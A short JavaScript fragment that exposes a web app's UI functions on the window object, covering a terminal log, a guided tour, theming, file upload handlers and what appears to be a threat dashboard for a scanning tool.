window.toggleTerminalAutoScroll = toggleTerminalAutoScroll;
window.clearTerminalLogs = clearTerminalLogs;
window.copyTerminalLogs = copyTerminalLogs;
window.toggleTheme = toggleTheme;
window.checkBackendHealth = checkBackendHealth;
window.startTour = startTour;
window.nextTourStep = nextTourStep;
window.prevTourStep = prevTourStep;
window.skipTour = skipTour;
window.finishTour = finishTour;
window.saveApiKey = saveApiKey;
window.openModal = openModal;
window.closeModal = closeModal;
window.handleDragOver = handleDragOver;
window.handleDragLeave = handleDragLeave;
window.handleFileDrop = handleFileDrop;
window.handleFilePicked = handleFilePicked;
window.escapeHtml = escapeHtml;
window.GLOSSARY = GLOSSARY;
window.RULES_EXPLANATION = RULES_EXPLANATION;
window.getRuleExplanation = getRuleExplanation;
window.generateHumanSummarySentence = generateHumanSummarySentence;
window.updateThreatDashboard = updateThreatDashboard;
window.setTheme = setTheme;
window.initTheme = initTheme;
window.renderActionGuidance = renderActionGuidance;
window.renderFindingsViews = renderFindingsViews;
window.updatePipelineStepper = updatePipelineStepper;
window.resetPipelineStepper = resetPipelineStepper;

